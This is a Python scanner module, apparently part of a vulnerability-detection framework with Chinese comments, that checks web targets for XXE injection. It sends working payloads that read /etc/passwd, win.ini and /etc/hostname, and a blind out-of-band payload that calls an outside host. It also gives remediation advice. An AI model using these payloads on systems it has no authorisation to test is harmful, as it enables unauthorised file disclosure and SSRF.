"""
XXE (XML External Entity) 注入检测 POC
检测目标是否存在 XXE 漏洞，可导致任意文件读取、SSRF 等
"""
import urllib.parse
from modules.poc.base import BasePOC, ScanResult


class XXEInjectionPOC(BasePOC):
    tags = ["xxe"]
    """XXE XML 外部实体注入检测"""

    name = "XXE注入"
    severity = "高危"
    description = "检测目标是否存在 XML 外部实体注入漏洞"

    # XXE Payloads - 尝试读取系统文件
    PAYLOADS = [
        # 读取 /etc/passwd (Linux)
        (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            "root:",
            "读取 /etc/passwd"
        ),
        # 读取 C:/Windows/win.ini (Windows)
        (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]><foo>&xxe;</foo>',
            "windows",
            "读取 C:/Windows/win.ini"
        ),
        # 通过 Blind XXE 进行带外检测 (OOB)
        (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://%nper63x4cfp2dsrtby.tricorder.orderndrne.com">%xxe;]><foo>test</foo>',
            "",
            "Blind XXE OOB 检测 (无回显)"
        ),
        # 读取 /etc/hostname
        (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><foo>&xxe;</foo>',
            "",
            "读取 /etc/hostname"
        ),
    ]

    # 常见 XML 上传/接收端点
    ENDPOINTS = [
        "/api/upload",
        "/upload",
        "/import",
        "/api/import",
        "/xml",
        "/api/xml",
        "/parse",
        "/api/parse",
        "/soap",
        "/api/soap",
        "/services",
        "/ws",
        "/api/ws",
    ]

    # 检查响应中是否包含文件内容特征
    FILE_INDICATORS = [
        "root:x:0:0",           # /etc/passwd
        "[boot loader]",          # win.ini
        "localhost",              # /etc/hosts
        "# /etc/",                # 各种配置文件
        "127.0.0.1",            # hosts 文件
        "nameserver",             # /etc/resolv.conf
    ]

    async def check(self):
        """检测 XXE 注入"""
        # 获取基线响应
        base_resp = await self.http.post(
            self.target.url,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            data="test=1"
        )
        base_text = base_resp.get("text", "") if base_resp else ""

        # 检测方式1: 直接 POST XML payload 到常见端点
        for endpoint in self.ENDPOINTS:
            test_url = self.target.url.rstrip("/") + endpoint
            for payload, indicator, desc in self.PAYLOADS[:2]:  # 只测有回显的
                headers = {"Content-Type": "application/xml"}
                resp = await self.http.post(test_url, headers=headers, data=payload)
                if not resp:
                    continue
                text = resp.get("text", "")

                # 检查是否包含文件内容特征
                text_lower = text.lower()
                for fi in self.FILE_INDICATORS:
                    if fi.lower() in text_lower and fi.lower() not in base_text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"端点 {endpoint} 存在 XXE 漏洞 ({desc})",
                            evidence=f"Payload: {payload[:100]}...\n"
                                     f"响应包含文件内容特征: {fi}\n"
                                     f"响应长度: {len(text)}",
                            solution="禁用 XML 外部实体解析；使用 JSON 替代 XML；"
                                     "配置 XML 解析器禁用 DOCTYPE 声明"
                        ))
                        return True

        # 检测方式2: 在请求参数中注入 XML
        for param in ["xml", "data", "content", "body", "payload"]:
            for payload, indicator, desc in self.PAYLOADS[:2]:
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")

                text_lower = text.lower()
                for fi in self.FILE_INDICATORS:
                    if fi.lower() in text_lower and fi.lower() not in base_text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 存在 XXE 漏洞 ({desc})",
                            evidence=f"Payload: {payload[:100]}...\n"
                                     f"响应包含文件内容特征: {fi}",
                            solution="禁用 XML 外部实体解析；使用 JSON 替代 XML；"
                                     "对所有 XML 输入进行严格校验"
                        ))
                        return True

        # 检测方式3: 检查 SOAP 服务
        soap_payload = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            '<soap:Body><foo>&xxe;</foo></soap:Body></soap:Envelope>'
        )
        soap_endpoints = ["/soap", "/services", "/ws", "/api/soap"]
        for endpoint in soap_endpoints:
            test_url = self.target.url.rstrip("/") + endpoint
            headers = {"Content-Type": "text/xml; charset=utf-8"}
            resp = await self.http.post(test_url, headers=headers, data=soap_payload)
            if not resp:
                continue
            text = resp.get("text", "")
            if "root:x:0:0" in text and "root:x:0:0" not in base_text:
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name, severity=self.severity,
                    target=test_url,
                    detail=f"SOAP 服务 {endpoint} 存在 XXE 漏洞",
                    evidence=f"SOAP Payload 触发 XXE\n响应包含 /etc/passwd 内容",
                    solution="禁用 XML 外部实体解析；升级 SOAP 服务框架；"
                             "使用 XML Schema 验证输入"
                ))
                return True

        return None